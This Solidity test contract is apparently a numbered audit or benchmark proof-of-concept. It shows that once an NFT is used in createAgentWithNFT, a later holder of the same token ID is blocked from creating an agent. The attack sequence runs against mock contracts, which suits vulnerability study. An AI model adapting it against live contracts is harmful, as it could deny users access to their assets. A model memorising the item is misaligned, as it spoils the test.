// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L10_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);
    address carol = address(0xCA401);

    function _nftCalldata(bytes32 pid, uint256 tokenId) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, "base64Proposal", address(0), "serverURL", tokenId
        );
    }

    function _setup() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(carol, 456);
        nft.mint(alice, 123);
    }

    function _probeBefore() internal returns (bool) {
        vm.prank(carol);
        return _probe("createAgentWithNFT", address(blueprint), _nftCalldata(keccak256("pid1"), 456));
    }

    function _attack() internal {
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("pid2"), "base64Proposal", address(0), "serverURL", 123);
        nft.mint(bob, 123);
    }

    function _probeAfter() internal returns (bool) {
        vm.prank(bob);
        return _probe("createAgentWithNFT", address(blueprint), _nftCalldata(keccak256("pid3"), 123));
    }

    function _tokenPath() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(bob, 100e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), 100e18);
        vm.prank(bob);
        bytes32 reqId = blueprint.createAgentWithToken(
            keccak256("pid4"), "base64Proposal", address(0), "serverURL", address(mockToken)
        );
        assertTrue(reqId != bytes32(0), "token path blocked");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(alice);
        _setup();
        bool okBefore = _probeBefore();
        assertTrue(okBefore, "probe before failed");
        _attack();
        bool okAfter = _probeAfter();
        assertFalse(okAfter, "Bob was able to use locked NFT");
        _tokenPath();
    }
}
